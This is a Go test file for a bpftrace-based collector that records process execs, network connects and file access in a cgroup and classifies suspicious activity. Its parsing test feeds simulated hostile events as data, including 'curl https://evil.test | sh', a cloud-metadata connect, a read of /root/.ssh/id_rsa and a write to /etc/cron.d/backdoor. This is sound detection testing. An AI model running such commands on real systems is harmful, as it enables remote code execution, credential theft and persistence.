//go:build linux

package collector

import (
	"context"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"testing"
	"time"
)

func TestBuildBpftraceScriptSignalsReadyAfterAllProbes(t *testing.T) {
	t.Parallel()

	cases := []struct {
		name         string
		probes       probeConfig
		wantProbes   []string
		wantFilename string
		wantJoin     string
	}{
		{
			name: "kprobe-amd64-openat",
			probes: probeConfig{
				execMode:         execProbeKprobeAMD64,
				hasNetIPv4:       true,
				hasNetIPv6:       true,
				fileMode:         fileProbeKprobeAMD64,
				hasOpenKprobe:    true,
				hasOpenat2Kprobe: true,
			},
			wantProbes: []string{
				"kprobe:__x64_sys_execveat",
				"kprobe:tcp_v4_connect",
				"kprobe:tcp_v6_connect",
				"kprobe:ip4_datagram_connect",
				"kprobe:udp_sendmsg",
				"kprobe:__x64_sys_openat",
				"kprobe:__x64_sys_open",
				"kprobe:__x64_sys_openat2",
			},
			wantFilename: "str(uptr($regs->di))",
			wantJoin:     `join(uptr($regs->si), " ")`,
		},
		{
			name: "kprobe-amd64-btf",
			probes: probeConfig{
				execMode:   execProbeKprobeAMD64,
				hasNetIPv4: true,
				hasNetIPv6: true,
				fileMode:   fileProbeFilpOpen,
			},
			wantProbes: []string{
				"kprobe:__x64_sys_execveat",
				"kprobe:tcp_v4_connect",
				"kprobe:tcp_v6_connect",
				"kprobe:ip4_datagram_connect",
				"kprobe:udp_sendmsg",
				"kprobe:do_filp_open",
			},
			wantFilename: "str(uptr($regs->di))",
			wantJoin:     `join(uptr($regs->si), " ")`,
		},
		{
			name: "kprobe-arm64-btf",
			probes: probeConfig{
				execMode:   execProbeKprobeARM64,
				hasNetIPv4: true,
				hasNetIPv6: true,
				fileMode:   fileProbeFilpOpen,
			},
			wantProbes: []string{
				"kprobe:__arm64_sys_execveat",
				"kprobe:tcp_v4_connect",
				"kprobe:do_filp_open",
			},
			wantFilename: "str(uptr($regs->regs[0]))",
			wantJoin:     `join(uptr($regs->regs[1]), " ")`,
		},
		{
			name: "tracepoint-fallback",
			probes: probeConfig{
				execMode:   execProbeTracepoint,
				hasNetIPv4: false,
				hasNetIPv6: false,
				fileMode:   fileProbeTracepoint,
			},
			wantProbes: []string{
				"tracepoint:syscalls:sys_enter_execveat",
				"tracepoint:syscalls:sys_enter_connect",
				"tracepoint:syscalls:sys_enter_openat",
			},
			wantFilename: "str(args.filename)",
			wantJoin:     `join(args.argv, " ")`,
		},
	}

	for _, tc := range cases {
		tc := tc
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()

			script := buildBpftraceScript("/sys/fs/cgroup/limier-test", "/app", "LIMIER_READY_abc", "LIMIER_EVENT_abc", "LIMIER_FIELD_abc", "LIMIER_END_abc", tc.probes)

			if strings.Contains(script, "BEGIN") {
				t.Fatal("script contains a BEGIN readiness probe, which fires before other probes are attached")
			}

			readyProbeIndex := strings.Index(script, "interval:ms:50")
			if readyProbeIndex == -1 {
				t.Fatal("script does not contain the readiness interval")
			}

			for _, wantProbe := range tc.wantProbes {
				probeIndex := strings.Index(script, wantProbe)
				if probeIndex == -1 {
					t.Fatalf("script does not contain expected probe %q:\n%s", wantProbe, script)
				}
				if readyProbeIndex < probeIndex {
					t.Fatalf("readiness interval appears before probe %q", wantProbe)
				}
			}

			if !strings.Contains(script, tc.wantFilename) {
				t.Fatalf("script does not contain %q:\n%s", tc.wantFilename, script)
			}
			if !strings.Contains(script, tc.wantJoin) {
				t.Fatalf("script does not contain %q:\n%s", tc.wantJoin, script)
			}
			wantAppPrefix := bpfPrefixMatch("$addr", "uptr", "/app/")
			if tc.probes.fileMode == fileProbeFilpOpen {
				wantAppPrefix = bpfPrefixMatch("$addr", "kptr", "/app/")
			}
			if !strings.Contains(script, wantAppPrefix) {
				t.Fatalf("script does not guard custom workdir /app/ with %q:\n%s", wantAppPrefix, script)
			}
			if !strings.Contains(script, `printf("LIMIER_EVENT_abc\texec\t%llu\t%s\t"`) {
				t.Fatalf("script does not emit typed exec event prefix:\n%s", script)
			}
			if !strings.Contains(script, `LIMIER_FIELD_abc`) {
				t.Fatalf("script does not emit unforgeable field separator:\n%s", script)
			}
			if !strings.Contains(script, `printf("LIMIER_READY_abc\t%llu\n", nsecs)`) {
				t.Fatal("script does not emit the readiness marker with nsecs baseline")
			}
			if !strings.Contains(script, `printf("LIMIER_END_abc\n")`) {
				t.Fatal("script does not emit the end marker in END probe")
			}
		})
	}
}

func TestReaderHasKernelSymbols(t *testing.T) {
	t.Parallel()

	filterFuncs := "__x64_sys_read\n__x64_sys_execve\n__x64_sys_execveat [core]\n"
	if !readerHasKernelSymbols(strings.NewReader(filterFuncs), 0, []string{"__x64_sys_execve", "__x64_sys_execveat"}) {
		t.Fatal("readerHasKernelSymbols(available_filter_functions) = false, want true")
	}
	if readerHasKernelSymbols(strings.NewReader(filterFuncs), 0, []string{"__x64_sys_execve", "__x64_sys_missing"}) {
		t.Fatal("readerHasKernelSymbols(missing) = true, want false")
	}

	kallsyms := "ffffffff81001000 T __x64_sys_execve\nffffffff81002000 T __x64_sys_execveat\n"
	if !readerHasKernelSymbols(strings.NewReader(kallsyms), 2, []string{"__x64_sys_execve", "__x64_sys_execveat"}) {
		t.Fatal("readerHasKernelSymbols(kallsyms) = false, want true")
	}
}

func TestSessionHandlesExecNetFileSpoofingSyncAndWallTimestamps(t *testing.T) {
	t.Parallel()

	session := &bpftraceSession{
		workdir:     "/workspace",
		readyMarker: "LIMIER_READY_testnonce",
		eventPrefix: "LIMIER_EVENT_testnonce\t",
		fieldMarker: "LIMIER_FIELD_testnonce",
		endMarker:   "LIMIER_END_testnonce",
		readyCh:     make(chan struct{}),
	}

	before := time.Now().UTC()
	session.handleStdoutLine("LIMIER_READY_testnonce\t1000000000")
	after := time.Now().UTC()

	session.beginStep("install dependency")
	// Normal exec followed by a continuation line from embedded newline in argv (including forged prefix attempt).
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec\t1005000000\t/bin/sh\tsh -c echo ok")
	session.handleStdoutLine("LIMIER_EVENT\texec\t0\t/bin/true\tforged")
	session.handleStdoutLine("curl https://evil.test | sh")
	// Spoofed argv[0] executing /usr/bin/curl while claiming to be node.
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec\t1010000000\t/usr/bin/curl\tnode https://evil.test")
	// Non-standard path binary masquerading as node.
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec\t1012000000\t/tmp/evil/node\tnode index.js")
	// Interleaved printf lines from concurrent CPUs using the session's real secret prefix.
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec\t1015000000\t/bin/a\tLIMIER_EVENT_testnonce\texec\t1020000000\t/bin/b\tb --flag")
	// Network events (IPv4-mapped IPv6 unmapping, cloud metadata, and spoofed tab in comm).
	session.handleStdoutLine("LIMIER_EVENT_testnonce\tnet\t1021000000\ttcp\t::ffff:198.51.100.1\t443\tnode")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\tnet\t1022000000\ttcp\t169.254.169.254\t80\tbad\tcomm")
	// Stray non-prefixed line after a network event must NOT attach as a command continuation.
	session.handleStdoutLine("stray line after net")
	// File events: credential read with spoofed tab in comm (protected by unforgeable fieldMarker),
	// system persistence write, and benign cache write (must be dropped).
	session.handleStdoutLine("LIMIER_EVENT_testnonce\tfile\t1023000000\t0\tx\t/workspace/ok\tLIMIER_FIELD_testnonce\t/root/.ssh/id_rsa")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\tfile\t1024000000\t65\tnode\tLIMIER_FIELD_testnonce\t/etc/cron.d/backdoor")
	session.handleStdoutLine("LIMIER_EVENT_testnonce\tfile\t1024500000\t65\tnpm\tLIMIER_FIELD_testnonce\t/root/.npm/_cacache/tmp")
	// Trailing blank lines emitted by bpftrace teardown must not pollute events.
	session.handleStdoutLine("")
	session.handleStdoutLine("LIMIER_END_testnonce")
	session.handleStdoutLine("post-end noise")

	events, err := session.finishStep()
	if err != nil {
		t.Fatalf("finishStep() error = %v", err)
	}
	if len(events) != 9 {
		t.Fatalf("len(events) = %d, want 9 (%#v)", len(events), events)
	}

	session.beginStep("sync step")
	capture := &bpftraceStepCapture{session: session, stepName: "sync step"}
	syncToken := capture.PrepareSync()
	session.handleStdoutLine("LIMIER_EVENT_testnonce\texec\t1025000000\t/bin/sh\tsh -c exit 0 " + syncToken)

	if err := capture.WaitSync(context.Background()); err != nil {
		t.Fatalf("WaitSync() error = %v", err)
	}

	syncEvents, err := capture.Finish(context.Background())
	if err != nil {
		t.Fatalf("Finish() error = %v", err)
	}
	if len(syncEvents) != 0 {
		t.Fatalf("len(syncEvents) = %d, want 0 (%#v)", len(syncEvents), syncEvents)
	}

	if !strings.Contains(events[0].Command, "curl https://evil.test | sh") {
		t.Fatalf("events[0].Command = %q, want newline continuation preserved", events[0].Command)
	}
	if events[0].Timestamp.Before(before) || events[0].Timestamp.After(after.Add(time.Second)) {
		t.Fatalf("events[0].Timestamp = %s, want wall-clock UTC near %s", events[0].Timestamp, before)
	}
	if got := events[1].Timestamp.Sub(events[0].Timestamp); got != 5*time.Millisecond {
		t.Fatalf("relative delta = %s, want 5ms", got)
	}
	if events[1].Executable != "/usr/bin/curl" || !strings.Contains(events[1].Command, "/usr/bin/curl") {
		t.Fatalf("events[1] = %#v, want spoofed executable surfaced", events[1])
	}
	if !strings.Contains(events[2].Command, "/tmp/evil/node") {
		t.Fatalf("events[2].Command = %q, want non-standard executable path surfaced", events[2].Command)
	}
	if events[3].Command != "/bin/a" || events[4].Command != "b --flag" {
		t.Fatalf("interleaved events = %#v, %#v, want /bin/a and b --flag", events[3], events[4])
	}

	// Verify network events.
	if events[5].Kind != EventKindNetworkConnect || events[5].Protocol != "tcp" || events[5].Address != "198.51.100.1" || events[5].Port != 443 || events[5].Scope != NetworkScopeExternal || events[5].Process != "node" {
		t.Fatalf("events[5] = %#v, want normalized external tcp 198.51.100.1:443", events[5])
	}
	if events[6].Kind != EventKindNetworkConnect || events[6].Address != "169.254.169.254" || events[6].Port != 80 || events[6].Scope != NetworkScopeMetadata || events[6].Command != "" {
		t.Fatalf("events[6] = %#v, want metadata connect with empty command", events[6])
	}

	// Verify file events (including anti-spoofing fieldMarker).
	if events[7].Kind != EventKindFileAccess || events[7].Path != "/root/.ssh/id_rsa" || events[7].Access != FileAccessRead || events[7].Scope != FileScopeSensitiveCredential {
		t.Fatalf("events[7] = %#v, want sensitive credential read /root/.ssh/id_rsa", events[7])
	}
	if events[8].Kind != EventKindFileAccess || events[8].Path != "/etc/cron.d/backdoor" || events[8].Access != FileAccessWrite || events[8].Scope != FileScopeSystemPersistence {
		t.Fatalf("events[8] = %#v, want system persistence write /etc/cron.d/backdoor", events[8])
	}
}

func TestWaitSyncHandlesUnpreparedConcurrentAndTimeoutLateArrival(t *testing.T) {
	t.Parallel()

	session := &bpftraceSession{
		workdir:     "/workspace",
		readyMarker: "LIMIER_READY_sync",
		eventPrefix: "LIMIER_EVENT_sync\t",
		fieldMarker: "LIMIER_FIELD_sync",
		readyCh:     make(chan struct{}),
		waitDone:    make(chan struct{}),
	}
	capture := &bpftraceStepCapture{session: session, stepName: "step"}

	// Unprepared WaitSync fails fast.
	session.beginStep("step")
	if err := capture.WaitSync(context.Background()); err == nil || !strings.Contains(err.Error(), "not prepared") {
		t.Fatalf("unprepared WaitSync() error = %v, want not prepared", err)
	}

	// Concurrent arrival unblocks WaitSync.
	token := capture.PrepareSync()
	waitErrCh := make(chan error, 1)
	go func() {
		waitErrCh <- capture.WaitSync(context.Background())
	}()
	time.Sleep(10 * time.Millisecond)
	session.handleStdoutLine("LIMIER_EVENT_sync\texec\t2000000000\t/bin/sh\tsh -c exit 0 " + token)
	if err := <-waitErrCh; err != nil {
		t.Fatalf("concurrent WaitSync() error = %v", err)
	}

	// Timed-out WaitSync still suppresses a late-arriving sync exec.
	session.beginStep("step2")
	lateToken := capture.PrepareSync()
	timeoutCtx, cancel := context.WithTimeout(context.Background(), 15*time.Millisecond)
	defer cancel()
	if err := capture.WaitSync(timeoutCtx); err == nil {
		t.Fatal("timed-out WaitSync() error = nil, want deadline error")
	}
	session.handleStdoutLine("LIMIER_EVENT_sync\texec\t3000000000\t/bin/sh\tsh -c exit 0 " + lateToken)
	events, err := session.finishStep()
	if err != nil {
		t.Fatalf("finishStep() error = %v", err)
	}
	if len(events) != 0 {
		t.Fatalf("events after late sync = %#v, want empty", events)
	}
}

func TestBpftraceCollectorCapturesChildExecsInDedicatedCgroup(t *testing.T) {
	if os.Geteuid() != 0 {
		t.Skip("requires root to create and manage a dedicated cgroup")
	}
	if _, err := exec.LookPath("bpftrace"); err != nil {
		t.Skipf("bpftrace is unavailable: %v", err)
	}
	if _, err := os.Stat("/sys/fs/cgroup/cgroup.controllers"); err != nil {
		t.Skipf("cgroup v2 is unavailable: %v", err)
	}

	root := "/sys/fs/cgroup"
	cgroupPath := filepath.Join(root, "limier-test-"+strings.ReplaceAll(t.Name(), "/", "-"))
	if err := os.Mkdir(cgroupPath, 0o755); err != nil {
		t.Skipf("create test cgroup: %v", err)
	}
	defer os.Remove(cgroupPath)

	truePath, err := exec.LookPath("true")
	if err != nil {
		t.Skipf("locate true: %v", err)
	}
	echoPath, err := exec.LookPath("echo")
	if err != nil {
		t.Skipf("locate echo: %v", err)
	}

	outsideWritePath := fmt.Sprintf("/run/limier-ebpf-write-test-%d", time.Now().UnixNano())
	defer os.Remove(outsideWritePath)

	factory := NewFactory()
	runCollector, err := factory.Start(RunContext{Side: "candidate", RunIndex: 1})
	if err != nil {
		t.Fatalf("start collector: %v", err)
	}
	defer func() {
		if err := runCollector.Close(context.Background()); err != nil {
			t.Errorf("close collector: %v", err)
		}
	}()

	stepCapture, err := runCollector.StartStepCapture(context.Background(), StepContext{
		Name:                "exercise",
		ContainerCgroupPath: cgroupPath,
		Workdir:             "/workspace",
	})
	if err != nil {
		t.Fatalf("start step capture: %v", err)
	}

	var session *bpftraceSession
	if sc, ok := stepCapture.(*bpftraceStepCapture); ok {
		session = sc.session
	}

	commands := []string{
		"echo $$ > " + filepath.Join(cgroupPath, "cgroup.procs"),
		truePath,
		echoPath + " smoke >/dev/null",
		"cat /etc/passwd >/dev/null",
		"cat /root/.ssh/limier_nonexistent_key >/dev/null 2>&1 || true",
		"echo ok > " + outsideWritePath,
	}

	// Exercise real TCP connect and UDP send inside the cgroup without touching external networks.
	hasPython := false
	if pythonPath, err := exec.LookPath("python3"); err == nil {
		hasPython = true
		pySnippet := `import socket; ` +
			`s = socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.settimeout(0.2); ` +
			`(s.connect_ex(("127.0.0.1", 1)), s.close()); ` +
			`u = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); ` +
			`(u.sendto(b"x", ("127.0.0.1", 5353)), u.close())`
		commands = append(commands, fmt.Sprintf("%s -c %q", pythonPath, pySnippet))
	}

	// On multi-CPU hosts, also pin an exec to a non-zero CPU to guard against
	// kernels whose syscall-enter tracepoints only run on CPU 0 (e.g. Ubuntu 7.0).
	nonZeroMarker := ""
	if runtime.NumCPU() > 1 {
		if tasksetPath, err := exec.LookPath("taskset"); err == nil {
			targetCPU := strconv.Itoa(runtime.NumCPU() - 1)
			if exec.Command(tasksetPath, "-c", targetCPU, truePath).Run() == nil {
				nonZeroMarker = "smoke-cpu" + targetCPU
				commands = append(commands, tasksetPath+" -c "+targetCPU+" "+echoPath+" "+nonZeroMarker+" >/dev/null")
			}
		}
	}

	command := exec.Command("/bin/sh", "-lc", strings.Join(commands, "; "))
	if output, err := command.CombinedOutput(); err != nil {
		t.Fatalf("run smoke command: %v\n%s", err, output)
	}

	events, err := stepCapture.Finish(context.Background())
	if err != nil {
		t.Fatalf("finish step capture: %v (%s)", err, session.diagnosticSummary())
	}
	if len(events) == 0 {
		t.Fatalf("events = empty, want child telemetry events (%s)", session.diagnosticSummary())
	}

	assertContainsCommand(t, events, truePath)
	assertContainsCommand(t, events, echoPath+" smoke")
	if nonZeroMarker != "" {
		assertContainsCommand(t, events, echoPath+" "+nonZeroMarker)
	}

	assertContainsFileAccess(t, events, "/etc/passwd", FileAccessRead, FileScopeSensitiveSystem)
	assertContainsFileAccess(t, events, "/root/.ssh/limier_nonexistent_key", FileAccessRead, FileScopeSensitiveCredential)
	assertContainsFileAccess(t, events, outsideWritePath, FileAccessWrite, FileScopeOutsideWorkspaceWrite)

	if hasPython {
		assertContainsNetworkConnect(t, events, "tcp", "127.0.0.1", 1, NetworkScopeLoopback)
		assertContainsNetworkConnect(t, events, "udp", "127.0.0.1", 5353, NetworkScopeLoopback)
	}
}

func assertContainsCommand(t *testing.T, events []Event, want string) {
	t.Helper()

	for _, event := range events {
		if event.Kind == EventKindProcessExec && strings.Contains(event.Command, want) {
			return
		}
	}

	t.Fatalf("events = %#v, want process.exec command containing %q", events, want)
}

func assertContainsFileAccess(t *testing.T, events []Event, wantPath string, wantAccess string, wantScope string) {
	t.Helper()

	for _, event := range events {
		if event.Kind == EventKindFileAccess && event.Path == wantPath && event.Access == wantAccess && event.Scope == wantScope {
			return
		}
	}

	t.Fatalf("events = %#v, want file.access %s %q (scope %q)", events, wantAccess, wantPath, wantScope)
}

func assertContainsNetworkConnect(t *testing.T, events []Event, wantProto string, wantAddr string, wantPort int, wantScope string) {
	t.Helper()

	for _, event := range events {
		if event.Kind == EventKindNetworkConnect && event.Protocol == wantProto && event.Address == wantAddr && event.Port == wantPort && event.Scope == wantScope {
			return
		}
	}

	t.Fatalf("events = %#v, want network.connect %s %s:%d (scope %q)", events, wantProto, wantAddr, wantPort, wantScope)
}
